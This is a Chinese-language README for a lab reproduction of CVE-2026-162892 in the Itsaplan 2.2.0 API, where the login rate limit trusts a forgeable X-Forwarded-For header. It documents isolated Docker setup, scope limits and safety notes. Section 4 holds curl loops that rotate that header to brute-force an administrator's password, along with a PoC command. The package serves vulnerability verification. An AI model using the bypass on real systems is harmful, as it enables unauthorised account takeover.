# Itsaplan 2.2.0 漏洞复现交付（CVE-2026-162892）

本目录是 Itsaplan 2.2.0 API 的漏洞复现交付：种子 CVE-2026-162892（登录限速按客户端可伪造的
`X-Forwarded-For` 头建键，未认证攻击者可逐请求轮换该头来无限猜测口令，包括管理员账号）。
三件套为 `poc/cve-2026-162892.py`、`REPORT-CVE-2026-162892.md`、`evidence/CVE-2026-162892.pcap`，
登记在 `MANIFEST.json`。扩展候选检索（`itsaplan`，NVD API + CVE.org）无其它候选，记录在
`docs/CVE-2026-162892-nvd-candidates.md`。

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162892 | PASS | 272 | evidence/CVE-2026-162892.pcap | poc/cve-2026-162892.py | REPORT-CVE-2026-162892.md | control (no XFF)=[401, 401, 401, 429, 429, 429, 429, 429]; fixed XFF=[401, 401, 401, 429]; rotating XFF=[401, 401, 401, 401, 401, 401, 401, 200]; 8th guess hit 200 -> token -> get-session 200 with role=god admin account (victim-admin@itsaplan.test); cookie-less get-session did not return the account |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 1. 交付物与镜像导入

- 镜像 tag：`itsaplan:2.2.0`（`image.role = repro`）
- 镜像 digest：`sha256:fa481af761ba28d31747fd86b4cd01361f47b97621a6ef637301fa19bb566c48`
- 镜像大小：434,087,006 字节
- 外部 tar（**不在交付目录内**）：位于 `/home/wsl/chat/docker_tar/`，文件名为 `itsaplan_*.tar`
  - tar sha256 / 字节数：见 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes`
  - 校验和以本目录 `MANIFEST.json` 为准；本交付不生成 `.tar.sha256` 伴生文件

导入与校验：

```bash
# 1) 找到外部 tar 并校验（输出应与 MANIFEST.json 的 image.tar_sha256 / image.tar_bytes 一致）
ls -l /home/wsl/chat/docker_tar/itsaplan_*.tar
sha256sum /home/wsl/chat/docker_tar/itsaplan_*.tar

# 2) 导入镜像
docker load -i /home/wsl/chat/docker_tar/itsaplan_2.2.0_w018.tar
docker image inspect -f '{{.Id}} {{.Size}}' itsaplan:2.2.0
```

导入后 `docker image inspect` 应显示 digest
`sha256:fa481af761ba28d31747fd86b4cd01361f47b97621a6ef637301fa19bb566c48`、大小 434,087,006 字节。

镜像构成：从 github.com/croffasia/itsaplan `v2.2.0` 源码（提交
`2b776dde621201d0538fe7b0afe073cd01eb1983`）按上游 `apps/api/Dockerfile` 的同一运行时
（Alpine 3.23 + bun 1.4.4，bun 二进制取自上游发布镜像 `ghcr.io/croffasia/itsaplan-api:2.2.0`）
重建的 **API 服务镜像**：`bun install --frozen-lockfile --filter api --production` 安装依赖后，
只 COPY API 运行时源码（`apps/api` 与 `packages/*`，应用代码与 SQL migration 原样保留）。
镜像默认 CMD 为 `bun run packages/db/src/migrate.ts && bun run apps/api/src/index.ts`：启动时先对
Postgres 应用 migration，再监听 3000 端口。构建材料（`docker/`、`work/`、源码 clone）是构建期目录，
交付前由 `clean-delivery.sh` 归档到兄弟目录 `itsaplan_2.2.0_build/`。

## 2. 镜像瘦身审计摘要

- `slimming.profile = repro-rebuild`（允许重建瘦身）
- `before_bytes = 893,840,019`（上游发布镜像 `ghcr.io/croffasia/itsaplan-api:2.2.0` 的大小）
- `after_bytes = 434,087,006`（最终交付镜像，-51.4%）
- `verified_digest = sha256:fa481af761ba28d31747fd86b4cd01361f47b97621a6ef637301fa19bb566c48`
- `methods`：`multi-stage-build`、`trim-web-only-node-deps`、`drop-drizzle-snapshot-json`、
  `copy-only-api-runtime-source`、`same-layer-prune`、`drop-bun-install-cache`

（before/after 字节数与 digest 由 `slim-audit.sh` 在最终验证之后实测写入 `MANIFEST.json`。
被裁掉的是 API 运行时不需要的 web 依赖（next / @next/swc / react / react-dom / caniuse-lite /
@img/sharp / typescript）与 drizzle 生成期 snapshot JSON；`packages/auth` 等应用源码与
`packages/db/drizzle/*.sql` + `meta/_journal.json` 未改动。）

## 3. 启动容器

需要一个 Postgres 17 实例（**与上游 `docker-compose.yml` 一致**）。下面只把 API 端口绑到
`127.0.0.1`（非 host 网络）：

```bash
docker network create itsaplan-net 2>/dev/null || true
docker rm -f itsaplan-pg itsaplan-api 2>/dev/null || true
docker run -d --name itsaplan-pg --network itsaplan-net \
  -e POSTGRES_USER=itsaplan -e POSTGRES_PASSWORD=itsaplan_test_pw -e POSTGRES_DB=itsaplan \
  postgres:17-alpine
# 等 pg_isready 后再起 API（API 镜像启动时会重试连接并自动跑 migration）
docker run -d --name itsaplan-api --network itsaplan-net -p 127.0.0.1:13818:3000 \
  -e NODE_ENV=production -e API_PORT=3000 \
  -e DATABASE_URL='postgres://itsaplan:itsaplan_test_pw@itsaplan-pg:5432/itsaplan' \
  -e BETTER_AUTH_SECRET='itsaplan-repro-placeholder-secret-0123456789' \
  -e APP_ENCRYPTION_KEY='aXRzYXBsYW4tcmVwcm8tcGxhY2Vob2xkZXItZW5jcnlwdGlvbi1rZXk=' \
  -e API_URL='http://127.0.0.1:13818' \
  -e APP_URL='http://127.0.0.1:13819' \
  itsaplan:2.2.0
# 就绪判据：日志出现 "✅ Migrations applied" 与 "API running"，且根路径返回 200
docker logs itsaplan-api | tail -5
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' http://127.0.0.1:13818/
```

- 容器内服务：Itsaplan API（bun + Elysia + better-auth）监听 **3000**。
- 生效端口：固定映射时是宿主 `127.0.0.1:13818`；若用 `docker run -itdP itsaplan:2.2.0`，**`-P` 每次
  重新分配宿主端口**，必须用 `docker port <容器名> 3000` 现查，且 `-P` 会发布到宿主所有接口——仅限
  隔离实验网。
- 关键环境变量（**漏洞默认态**）：**不要设置** `CLIENT_IP_HEADER` 与 `TRUSTED_PROXIES`——两者置空时
  better-auth 默认以客户端提供的 `X-Forwarded-For` 作为限流键（漏洞所在）；设置 `CLIENT_IP_HEADER`
  或在前方部署剥离客户端 XFF 的反向代理会改变这一前提。
- 默认凭据：镜像本身没有预置账号/口令。注册接口默认开放（`registration: open`），**全新实例上
  第一个注册的账号即 `role=god` 实例管理员**，因此 PoC 自己通过 `POST /api/auth/sign-up/email`
  建立受害者管理员账号 `victim-admin@itsaplan.test`（口令见 PoC 源码），不需要任何预置凭据。
  Postgres 的账号/口令、`BETTER_AUTH_SECRET`、`APP_ENCRYPTION_KEY` 均由上面命令的环境变量指定，
  示例里是一次性占位值，实际部署应替换为 `openssl rand -base64 32` 等生成的真随机值。
- 漏洞复现**不需要认证**，也不依赖前置凭据。

## 4. 一键验证

```bash
# 对照（不带 X-Forwarded-For）：3 次 401 后第 4 次开始 429
for i in 1 2 3 4; do
  curl -s -o /dev/null -w '%{http_code} ' --noproxy '*' -X POST \
    http://127.0.0.1:13818/api/auth/sign-in/email \
    -H 'Content-Type: application/json' \
    -d '{"email":"victim-admin@itsaplan.test","password":"wrong"}'
done; echo

# 触发（逐请求轮换 X-Forwarded-For）：无 429，正确密码返回 200 + token
for i in 1 2 3 4; do
  curl -s -o /dev/null -w '%{http_code} ' --noproxy '*' -X POST \
    http://127.0.0.1:13818/api/auth/sign-in/email \
    -H 'Content-Type: application/json' -H "X-Forwarded-For: 203.0.113.$i" \
    -d '{"email":"victim-admin@itsaplan.test","password":"wrong"}'
done; echo

# 或者直接跑 PoC（约 15 秒；末行应为 REPRO_VERDICT: PASS ...）
python3 poc/cve-2026-162892.py --target http://127.0.0.1:13818
```

完整验证（自动抓包 + nonce 绑定 + 回写 MANIFEST）见 `REPORT-CVE-2026-162892.md` §4：
`repro-verify.sh poc/cve-2026-162892.py --project . --target http://127.0.0.1:13818 --cve CVE-2026-162892 --capture-port 13818 --force --update-manifest`。

## 5. 已知现象（不是镜像坏了）

- **首次启动约 5–10 秒**：API 镜像启动时先对空库应用全部 migration（约 250+ 个 SQL），日志里先是
  Postgres NOTICE 输出、然后是 `✅ Migrations applied` 与 `🦊 API running at http://localhost:3000`。
  期间连接数据库失败会自动重试（最多 15 次，每次 2 秒）。
- **限流窗口是 10 秒**：better-auth 的登录限流（默认 `signInRateLimit=3` / 10 秒窗口）状态在进程
  内存里。同一来源 IP 连续跑 PoC 时，PoC 开头会等 12 秒让窗口清空；若两次手动测试间隔太短，
  对照组的第一次请求可能直接就是 429（这是限流生效的表现，不是坏了）。
- **PoC 运行约 15–17 秒**：包含 12 秒限流窗口等待与 2 秒抓包落盘等待；`repro-verify.sh` 默认
  `--timeout 60` 足够。
- **账号重复**：PoC 会在首次运行时注册 `victim-admin@itsaplan.test`；重复运行会收到 422
  `USER_ALREADY_EXISTS_USE_ANOTHER_EMAIL`，PoC 将其视作"账号已存在"继续，不影响判定。
- **不要给容器加 `S3_*` 环境变量**：留空时上传功能关闭，API 正常启动；若配置了 S3 但未起
  minio/rustfs，附件相关接口会报错（不影响本漏洞路径）。
- **抓包**：`capture-pcap.sh` 的抓包状态在 `~/.cache/vuln-repro-capture/`；端口映射到宿主
  `127.0.0.1:13818` 后，`--capture-port 13818` 在宿主 `any` 接口即可抓到明文 HTTP（非 TLS）。

## 6. 安全声明

- 本镜像与示例命令是**漏洞复现环境**，不是生产部署。示例里的数据库口令、`BETTER_AUTH_SECRET`、
  `APP_ENCRYPTION_KEY` 是公开占位值，禁止用于任何真实部署。
- 该实例默认开放注册、默认限流可被 `X-Forwarded-For` 绕过，**严禁暴露到公网或不可信网络**；
  只在隔离实验网络/本机回环使用。
- 示例里 API 端口只绑定 `127.0.0.1`。用 `-P` 会把端口发布到宿主所有接口，仅在隔离环境临时使用。
- 本复现未修改宿主网络/路由/防火墙，未使用 host 网络或特权容器。

## 7. 边界（这个环境能证明什么、不能证明什么）

- **能证明**：Itsaplan 2.2.0 API 在默认自托管配置（`CLIENT_IP_HEADER` 未设置、无剥离 XFF 的反向
  代理）下，未认证攻击者通过逐请求轮换 `X-Forwarded-For` 绕过 3 次/10 秒的登录限流，无限猜测口令；
  实测 8 个候选即命中管理员（`role=god`）口令并拿到可用会话（`/api/auth/get-session` 返回该账号）。
- **不能证明 / 未测**：Web 前端（`apps/web` 不在镜像中）、worker/bot/minio、OAuth/Passkey 登录路径、
  反向代理前缀 XFF 的部署形态、高并发吞吐下的爆破速率、修复方案的效果。
- **版本标注差异**：GHSA 页面的 machine-readable 版本范围写 `<= 1.11.0`，而 GHSA 正文与 CVE 描述
  写 "through 2.2.0"；实测 2.2.0 受影响（2.2.0 也是上游当前最新 tag）。详见报告 §7。
- 镜像由上游 `v2.2.0` 源码重建（非上游镜像原样再打包），应用代码与 migration 未改动；上游镜像只
  用于取得同版本 bun 1.4.4 二进制与 before_bytes 对比。

## 8. 文件清单

- `MANIFEST.json` —— 交付契约（镜像、瘦身审计、CVE 条目与证据校验和）
- `README.md` —— 本文件
- `REPORT-CVE-2026-162892.md` —— 复现报告（结论、环境、步骤、PCAP 证据、对照、边界）
- `poc/cve-2026-162892.py` —— 单文件 PoC
- `evidence/CVE-2026-162892.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv` —— 抓包与校验和
- `docs/CVE-2026-162892-nvd-candidates.md` —— 关键词扩展候选检索记录（无其它候选）
